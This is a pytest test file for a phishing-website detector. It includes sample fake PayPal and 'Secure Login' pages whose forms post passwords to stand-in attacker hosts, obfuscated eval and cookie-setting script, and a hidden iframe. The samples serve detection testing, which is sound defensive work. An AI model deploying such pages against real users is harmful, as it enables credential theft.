"""
PhishShield AI – Website Detector Unit Tests
"""
import pytest
from backend.services.website_detector import WebsiteDetectorService

@pytest.fixture
def detector():
    return WebsiteDetectorService()


PAYPAL_FAKE_HTML = """
<html>
<head><title>PayPal - Log in to your account</title></head>
<body>
<div class="paypal-logo"></div>
<h1>Log in to PayPal</h1>
<form action="http://192.168.1.1/steal" method="POST">
  <input type="text" name="username" placeholder="Email">
  <input type="password" name="password" placeholder="Password">
  <button type="submit">Log In</button>
</form>
<script>
eval(atob("Y29uc29sZS5sb2coJ2hlbGxvJyk="));
document.cookie = "session=stolen";
</script>
</body>
</html>
"""

CLEAN_HTML = """
<html>
<head><title>Company Blog - Latest News</title></head>
<body>
<h1>Welcome to Our Blog</h1>
<p>This is a regular article about technology trends.</p>
<footer>© 2024 Company Inc.</footer>
</body>
</html>
"""

CREDENTIAL_HARVESTER_HTML = """
<html>
<head><title>Secure Login</title></head>
<body>
<form action="https://evil-collector.com/collect" method="POST">
  <input type="text" name="email">
  <input type="password" name="password">
  <input type="password" name="passwd">
</form>
</body>
</html>
"""


@pytest.mark.asyncio
async def test_brand_impersonation_detected(detector):
    """PayPal HTML should trigger brand impersonation detection."""
    result = await detector.analyze_html(PAYPAL_FAKE_HTML, "http://paypal-secure.tk")
    assert result["detected_brand"] == "paypal"
    assert result["impersonation_confidence"] > 0.3


@pytest.mark.asyncio
async def test_credential_harvesting_detected(detector):
    """Page with password inputs and external form action should be flagged."""
    result = await detector.analyze_html(CREDENTIAL_HARVESTER_HTML, "http://fake-login.xyz")
    assert result["has_login_form"] is True
    assert result["has_credential_harvesting"] is True


@pytest.mark.asyncio
async def test_suspicious_js_detected(detector):
    """eval() and cookie theft patterns should be flagged."""
    result = await detector.analyze_html(PAYPAL_FAKE_HTML, "http://evil.tk")
    assert result["has_suspicious_js"] is True


@pytest.mark.asyncio
async def test_clean_page_low_score(detector):
    """A regular blog page should score near zero."""
    result = await detector.analyze_html(CLEAN_HTML, "https://company.com/blog")
    assert result["risk_score"] < 0.3
    assert result["detected_brand"] is None


@pytest.mark.asyncio
async def test_phishing_flag_set_for_high_score(detector):
    """is_phishing should be True when risk score >= 0.4."""
    result = await detector.analyze_html(PAYPAL_FAKE_HTML, "http://paypal-evil.tk")
    assert result["is_phishing"] is True


@pytest.mark.asyncio
async def test_risk_score_bounded(detector):
    """Risk score must always be in [0, 1]."""
    result = await detector.analyze_html(PAYPAL_FAKE_HTML * 5, "http://evil.tk")
    assert 0.0 <= result["risk_score"] <= 1.0


@pytest.mark.asyncio
async def test_indicators_populated(detector):
    """Indicators list should not be empty for a phishing page."""
    result = await detector.analyze_html(PAYPAL_FAKE_HTML, "http://paypal-fake.tk")
    assert len(result["indicators"]) > 0


@pytest.mark.asyncio
async def test_iframe_detection(detector):
    """Hidden iframes should be detected."""
    html = '<html><body><iframe src="https://evil.com" style="display:none"></iframe></body></html>'
    result = await detector.analyze_html(html, "http://test.com")
    assert result["has_iframe_abuse"] is True
